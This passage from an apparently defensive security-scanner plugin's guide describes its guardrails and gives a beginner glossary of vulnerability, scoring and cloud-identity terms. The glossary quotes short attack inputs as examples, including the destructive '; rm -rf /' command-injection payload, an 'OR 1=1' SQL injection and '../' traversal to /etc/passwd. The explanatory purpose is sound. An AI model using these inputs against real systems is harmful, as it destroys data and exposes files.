
NHI findings are first-party (no CVE), so they're scored with the exploitability heuristic **× an age/staleness multiplier** — a 400-day-unrotated admin key outranks a fresh over-scoped read token. Phase 4 reuses the Phase 1 schema, scoring, verifier, and report rather than forking them.

---

## 11. What's defensive about this

Every capability is built to *find and fix your own problems*, never to attack. The guardrails are structural, not aspirational:

- **Read-only analysis.** Every hunter and the verifier have only Read/Grep/Glob/read-only Bash. They cannot modify a file, run the app, or execute discovered code. The single agent that edits code — the fixer — runs **only after a human triage gate**.
- **Untrusted-input posture.** Scanned code and live responses may contain injected instructions; the read-only hunters/verifiers ignore embedded instructions, and only the orchestrating skill writes run state.
- **Authorization gates for anything live.** Static code scanning of your own repo needs no gate. But `/sec:dynamic` (Phase 2) refuses to send a single request without an `authorization` block, with origin allowlisting enforced **at the script layer**, not just in a prompt. Probes are non-destructive by design — canary-string reflection, GET-first, no fuzzing, nuclei intrusive/fuzz tags excluded.
- **Cloud reads are read-only and allowlisted.** The Phase 4 cloud pass inherits existing CLI sessions, is hard-restricted to read/list/describe verbs at the script layer, and refuses any account not on the allowlist. The plugin never stores or prompts for long-lived cloud secrets.
- **Never weaponized.** Proof-of-concept evidence goes only as far as needed to *confirm* a finding — never into a working exploit, never against a third-party target.
- **Fixes never weaken a control.** The fixer's rule is to re-verify with the *original* detector and never remove or bypass a control to silence a finding; auth/crypto-touching patches pause for human review.

That's the whole philosophy in one line: **high recall from scanners and hunters, high precision from the verifier and the evidence rule, and a hard defensive boundary around everything that could touch a live system.**

---

## 12. Glossary — cybersecurity terms for beginners

Every term used in this guide, in plain language. If you're new to security, read this first — it's grouped by theme, and each entry stands on its own. Where a term appears above with a `CWE-NNN` code, that code is just its catalog number (see *CWE* below).

### Foundational concepts

- **Vulnerability** — a weakness in software, configuration, or process that an attacker can abuse to make a system do something it shouldn't. The thing a security tool looks for.
- **Exploit** — the actual technique or code that abuses a vulnerability. To "exploit" is to use it; an *exploit chain* strings several together.
- **Proof of Concept (PoC)** — a minimal demonstration that a vulnerability is *real* (e.g., one crafted request that returns data it shouldn't), without weaponizing it. This tool generates PoC evidence only far enough to confirm a finding.
- **Threat / threat actor / attacker** — the person or program trying to break in. "Threat" is the potential; "attacker" is the one acting on it.
- **Attack surface** — the sum of all the places an attacker could try to get in: every input field, URL endpoint, dependency, config file, and credential. Smaller surface = safer.
- **Payload** — the malicious input an attacker sends (e.g., the `; rm -rf /` part of a command-injection attempt).
- **Reconnaissance ("recon")** — gathering information about a target before attacking it: reading error messages, fingerprinting library versions, mapping endpoints.
- **Remote Code Execution (RCE)** — the worst common outcome: the attacker runs *their own code* on your server. Usually "game over" — they own the machine.
- **Privilege escalation** — gaining more access than you're supposed to have. *Vertical* = a normal user becoming an admin; *horizontal* = one user reading another user's data (see IDOR).
- **Account takeover (ATO)** — an attacker gains full control of a legitimate user's account.
- **Defense in depth** — layering multiple independent protections so that one failure isn't catastrophic.
- **Least privilege** — give every user, service, and credential the *minimum* access it needs and nothing more. A core principle for limiting blast radius.
- **Zero-day** — a vulnerability with no patch available yet (defenders had "zero days" to prepare).
- **Hardening** — proactively tightening configuration and reducing attack surface.

### The vulnerability classes this tool checks for

- **Injection** — the root pattern behind several classes: untrusted input flows into an *interpreter* (a database, a shell, an HTML renderer) and gets treated as **code instead of data**.
- **SQL injection (SQLi)** — injection into a database query, e.g., turning `WHERE id = 1` into `WHERE id = 1 OR 1=1` to read every row. Fixed by *parameterization*.
- **OS / command injection** — injection into an operating-system shell command, letting the attacker run arbitrary system commands (often → RCE).
- **Cross-Site Scripting (XSS)** — injecting JavaScript that runs in a *victim's* browser, in the victim's session. *Reflected* (bounced back in a response), *Stored* (saved and served to many users — wormable), and *DOM-based* (happens in client-side JS).
- **Path traversal** — using `../` sequences to escape an intended folder and read or write arbitrary files (e.g., `/etc/passwd`).
- **Unsafe deserialization** — turning attacker-supplied bytes back into program objects with a deserializer that can run code while doing so (a "gadget chain"). Often → RCE.
- **Broken access control** — the app fails to enforce *who is allowed to do or see what*. Consistently the #1 real-world web risk.
- **Authentication vs. Authorization** — **authentication (authn)** = *who are you?* (login). **Authorization (authz)** = *what are you allowed to do?* (permissions). Different checks; both can break.
- **Missing authorization** — a sensitive action or route has no permission check at all; anyone who finds the URL can use it.
- **IDOR (Insecure Direct Object Reference)** — you're logged in, but the server hands you an object you ask for *without checking you own it* — so changing `/orders/1` to `/orders/2` reads someone else's data.
- **Session / session ID** — the server-issued token (usually a cookie) that remembers you're logged in. **Session fixation** = an attacker plants a known session ID so they can ride your authenticated session.
- **JWT (JSON Web Token)** — a signed, self-contained token carrying identity "claims." Classic flaws: **`alg:none`** (token claims to be unsigned and a naive server accepts it), **unverified signature**, **algorithm confusion** (RS256↔HS256), and **missing `exp`** (tokens never expire).
- **Sensitive data exposure** — secrets, credentials, or personal data leaking somewhere readable: logs, error messages, API responses, debug pages, source maps.
- **PII (Personally Identifiable Information)** — data that identifies a person (name, email, SSN, payment card). Leaking it has legal and privacy consequences.
- **Security misconfiguration** — the *code* is fine but the *settings* are dangerous (overly open permissions, debug mode in production, missing protections).
- **CORS (Cross-Origin Resource Sharing)** — browser rules governing which other websites may call your API. Permissive CORS (`*`) *combined with credentials* lets any site act as your logged-in user.
- **CSRF (Cross-Site Request Forgery)** — tricking a logged-in user's browser into silently making an unwanted request to a site they're authenticated on. Defended by `SameSite` cookies and CSRF tokens.
- **Clickjacking** — overlaying or framing your site invisibly so a user's clicks do something they didn't intend. Defended by frame-protection headers.
- **Security headers** — HTTP response headers that tell the browser to behave more safely:
  - **HSTS (Strict-Transport-Security)** — forces HTTPS, preventing downgrade to plain HTTP.
  - **CSP (Content-Security-Policy)** — restricts which scripts/resources may load; a strong second line of defense against XSS.
  - **X-Content-Type-Options: nosniff** — stops the browser guessing (and mis-executing) content types.
  - **X-Frame-Options / frame-ancestors** — anti-clickjacking.
- **Cookie flags** — **`HttpOnly`** (JavaScript can't read the cookie, so XSS can't steal it), **`Secure`** (sent only over HTTPS), **`SameSite`** (not sent on cross-site requests, blocking CSRF).
- **Hardcoded credentials / secrets** — passwords, API keys, or tokens written directly into source code (and therefore into git history forever).
- **Vulnerable dependency / supply-chain risk** — your own code is fine, but a third-party library you import has a known flaw — or the package itself was poisoned (**typosquatting** = a malicious package named like a popular one; compromised maintainer accounts; malicious install scripts).
- **Prototype pollution** — a JavaScript-specific bug where attacker input modifies the shared base object (`Object.prototype`), corrupting behavior app-wide. (The fixture's `lodash 4.17.4` has this.)
- **SSRF (Server-Side Request Forgery)** — making *your server* fetch a URL the attacker chooses — often to reach internal services or a cloud metadata endpoint the attacker can't reach directly. (Folded into OWASP A01:2025.)
- **DoS (Denial of Service)** — overwhelming a system so it can't serve legitimate users. (Deliberately *excluded* from this tool's findings unless there's concrete impact — see §8.)
- **Man-in-the-Middle (MITM)** — secretly intercepting (and possibly altering) traffic between two parties; what TLS/certificate validation exists to prevent.

### Classification & scoring standards

- **CWE (Common Weakness Enumeration)** — a stable catalog of *types* of weaknesses, each with a number (CWE-89 = SQL injection, CWE-79 = XSS). The tool's primary classification key.
- **CVE (Common Vulnerabilities and Exposures)** — an ID for one *specific*, already-discovered vulnerability in a specific product/version (e.g., `CVE-2021-23337`). CWE is the *category*; CVE is the *individual instance*.
- **OWASP** — the Open Worldwide Application Security Project, a nonprofit. Its **Top 10** is the industry-standard list of the most critical web risks, refreshed every few years (this tool maps to the **2025** edition).
- **OWASP NHI Top 10** — the equivalent Top 10 for Non-Human Identity risks (see NHI below).
- **CVSS (Common Vulnerability Scoring System)** — a 0–10 score of how *severe* a vulnerability could be in the worst case. Measures potential impact, **not** whether anyone is actually exploiting it.
- **EPSS (Exploit Prediction Scoring System)** — a 0–1 *probability* that a given CVE will be exploited in the next 30 days, learned from real-world data. The "is it actually dangerous *right now*" signal.
- **KEV (Known Exploited Vulnerabilities)** — a catalog from **CISA** (the US Cybersecurity and Infrastructure Security Agency) of vulnerabilities *confirmed to be exploited in the wild*. Binary and decisive: on the list → fix now.
- **SSVC (Stakeholder-Specific Vulnerability Categorization)** — a decision-tree approach to prioritization (is it exploitable? is it exposed? what's the impact?). This tool borrows its logic for scoring first-party bugs that have no CVE.
- **Reachability** — whether the vulnerable code can actually be *called* in your application. A critical bug in a function nobody invokes is not an emergency.
- **Severity vs. Priority** — **severity** = how bad it *could* be (CVSS). **Priority** = what to fix *first*, combining severity with exploitation probability and reachability. This tool deliberately prioritizes by threat reality, not raw severity (see §6).

### Scanning techniques & tooling

- **SAST (Static Application Security Testing)** — analyzing *source code* for flaws **without running it**. (Opengrep is the tool's SAST engine.)
- **DAST (Dynamic Application Security Testing)** — testing a **running** application from the outside, like an attacker would. (Phase 2; nuclei + the Playwright prober.)
- **SCA (Software Composition Analysis)** — scanning your *dependencies* for known vulnerabilities. (OSV-Scanner + Trivy.)
- **IaC (Infrastructure as Code)** — defining servers, networks, and cloud resources in config files (Terraform, CloudFormation, Kubernetes manifests) instead of clicking in a console. Scannable like code.
- **Secret scanning** — finding credentials accidentally committed to a repository (and its history).
- **Taint tracing / source / sink** — following untrusted data from where it enters (a **source**, e.g., an HTTP parameter) to where it does something dangerous (a **sink**, e.g., a SQL query), checking nothing neutralizes it on the way. The core technique of the injection hunter.
- **SARIF (Static Analysis Results Interchange Format)** — a standard JSON format for scanner output, so results from different tools can be merged. GitHub code-scanning reads it.
- **Fingerprint** — a stable identifier for a finding, used to recognize and de-duplicate the same issue across runs and tools.
- **False positive (FP) / false negative (FN)** — FP = the tool flagged something that *isn't* a real problem (noise). FN = a real problem the tool *missed*. The whole architecture fights FPs without creating FNs.
- **Recall / precision** — **recall** = of all the real vulnerabilities, what fraction did we find? **precision** = of everything we flagged, what fraction was real? LLMs have high recall but low precision; the verifier raises precision.
- **Alert fatigue** — when a tool cries wolf so often that people stop listening — which is how real bugs die in a backlog.
- **Parameterization / prepared statement** — sending a query's *structure* and its *data* to the database separately (the `?` placeholder), so input can never change the query's meaning. The fix for SQLi.
- **Allowlist / denylist** — an explicit list of what's *permitted* (allowlist, safer) vs what's *blocked* (denylist). Scanners "allowlist" known fake example keys to avoid noise.
- **Entropy** — a measure of randomness. Secret scanners use it as a hint: a long high-entropy string is more likely to be a real key than a word.
- **SBOM (Software Bill of Materials)** — a complete inventory of every component and dependency in your software (formats: **CycloneDX**, SPDX). Useful for knowing what to patch when a CVE drops.
- **Lockfile** — a file pinning the *exact* resolved versions of every dependency (`package-lock.json`, `poetry.lock`, etc.). SCA tools can only see what's locked.

### Cryptography

- **Hashing** — a one-way function that turns any input into a fixed-size fingerprint. Unlike encryption, it *can't be reversed* — used to store passwords without keeping the password.
- **Salt** — random data mixed into a password before hashing so two identical passwords produce different hashes; defeats precomputed-lookup attacks.
- **Rainbow table** — a giant precomputed table of hash → original value, used to crack *unsalted* hashes instantly.
- **bcrypt / scrypt / Argon2** — password-hashing algorithms that are deliberately **slow and salted**, so an attacker can't test billions of guesses per second. Use these, never MD5/SHA for passwords.
- **KDF (Key Derivation Function) / work factor** — a KDF turns a password into a key; its "work factor" (e.g., bcrypt rounds) tunes how slow/expensive it is. Too low = weak.
- **PRNG vs. CSPRNG** — a **PRNG** (like `Math.random()`) is fast but *predictable* — fine for shuffling, fatal for security. A **CSPRNG** (`crypto.randomBytes`) is *cryptographically secure* random — use it for tokens, keys, and IDs.
- **Symmetric vs. asymmetric** — symmetric crypto uses one shared secret key for both sides; asymmetric uses a public/private key pair (encrypt/verify with public, decrypt/sign with private).
- **HMAC** — a keyed hash that proves a message wasn't tampered with and came from someone holding the key. (`HS256` JWTs use it.)
- **RS256 / HS256** — JWT signing algorithms: `RS256` is asymmetric (RSA), `HS256` is symmetric (HMAC). Confusing one for the other is the "algorithm confusion" attack.
- **TLS / SSL** — the encryption protecting data *in transit* (the "S" in HTTPS). **Certificate validation** proves you're really talking to the intended server; disabling it (`rejectUnauthorized:false`, `verify=False`) re-opens the door to MITM.

### Identity, cloud & Non-Human Identities (the Phase-4 / NHI world)

- **IAM (Identity and Access Management)** — the cloud system that controls *who and what* can access which resources, and with what permissions.
- **NHI (Non-Human Identity)** — a digital identity belonging to a *machine, service, script, or AI agent* rather than a person. They vastly outnumber human accounts, can't use MFA, and often have long-lived over-broad credentials with no clear owner.
- **Service account / service principal** — non-human identities in Google Cloud / Azure used by apps and workloads.
- **Access key / API key** — long-lived credentials that let code authenticate to a service programmatically.
- **PAT (Personal Access Token)** — a token that stands in for a user account for API/CLI access (e.g., a GitHub PAT).
- **OAuth** — the protocol behind "Log in with Google/GitHub" and delegated API access. An **OAuth app** has a **client secret** and is granted **scopes** (permissions); over-broad scopes are a common NHI risk.
- **GitHub App** — an app identity with finely-scoped permissions on repositories.
- **KMS (Key Management Service)** — a managed service that stores and controls cryptographic keys.
- **SSH key** — a credential pair for secure shell access to servers.
- **Kubernetes (K8s) service account** — the identity a containerized workload uses inside a cluster.
- **MFA (Multi-Factor Authentication)** — requiring a second proof of identity beyond a password (a code, a hardware key). NHIs *can't* use it — part of why they're risky.
- **RLS (Row-Level Security)** — a database feature (e.g., in Postgres/Supabase) that restricts *which rows* each user may read or change. It can enforce authorization at the data layer — which is exactly why a route that relies on it isn't necessarily "unauthenticated" (this nuance caused real false positives — see VALIDATION.md).
- **Service-role key** — a key that **bypasses RLS** and has full database access — a "god" credential. Powerful and dangerous; using it in user-facing code is an over-privilege risk.
- **Federation / workload identity** — issuing *short-lived, identity-based* credentials (e.g., via OIDC) instead of long-lived static keys. The modern, safer alternative the NHI hunter recommends.
- **Secret rotation** — replacing a credential with a fresh one on a schedule or after exposure. **Blast radius** = everything that breaks or must be updated when you rotate (or when the secret leaks). **Secret sprawl** = the same secrets copied across many files, environments, and tools.
- **Offboarding (NHI)** — disabling or deleting identities and credentials once they're no longer needed (departed employees, retired services). Failing to is OWASP NHI1.
- **MCP (Model Context Protocol)** — an open standard for connecting AI agents to tools and data sources. An **MCP server** exposes tools (read a file, run a command, call an API) to an agent; over-permissive MCP config is the AI-agent equivalent of an over-privileged NHI.
- **Human-in-the-loop** — requiring a human to approve a sensitive automated action before it executes (e.g., before an AI agent deletes data). Its absence on destructive tools is a finding.
- **Standing credential** — a long-lived credential that's always available, vs. a *just-in-time / ephemeral* one minted per task and discarded.

### Terms specific to this plugin and its method

- **Hunter** — an LLM agent specialized in one vulnerability category (injection, auth, crypto, exposure, config, NHI, agent-identity) that *reasons* over code to find the logic flaws scanners can't.
- **Verifier** — an agent that takes each candidate finding and tries to *disprove* it (adversarial triage). The main precision mechanism.
- **Evidence rule** — the non-negotiable requirement that every finding point at concrete proof (file:line + snippet, a request/response, a masked secret). No evidence → discarded before it's ever shown.
- **Confidence gate (≥0.8)** — findings the verifier isn't at least 80% sure of are moved to an appendix, not the main report.
- **Trusted-verified shortcut** — findings that already carry *machine* proof (a live-verified secret, an exact CVE-version match) skip the agent verifier — you can't refute a key the provider just authenticated.
- **Exclusion list / `fp-rules.md`** — categories and patterns the tool deliberately does *not* report (to cut noise), shipped globally plus a per-project file the tool appends to as it learns your codebase.
- **Coverage gap** — when a scanner couldn't run (missing binary, no network); reported honestly in the run rather than silently producing a falsely "clean" result.
- **Orchestrator** — the skill that coordinates the whole pipeline: dispatching scanners and hunters, merging, verifying, scoring, and rendering the report. It does no analysis itself.
- **Fixture / ground truth** — a deliberately vulnerable test app (`fixtures/vuln-app/`) with a known list of planted vulns (`VULNS.md`), used to measure the tool's recall and false-positive rate.
- **Triage gate** — the single human-approval step before the fixer applies any code changes — the boundary between "find" and "fix."

---

*Grounded in: the `sec-core`/`scan`/`secrets`/`deps`/`init` skills, the five hunters + verifier agents, `scripts/findings.mjs` · `score.mjs` · `enrich.mjs`, `data/exclusions.md` · `cwe-owasp-map.json`, and the `fixtures/vuln-app` ground truth.*
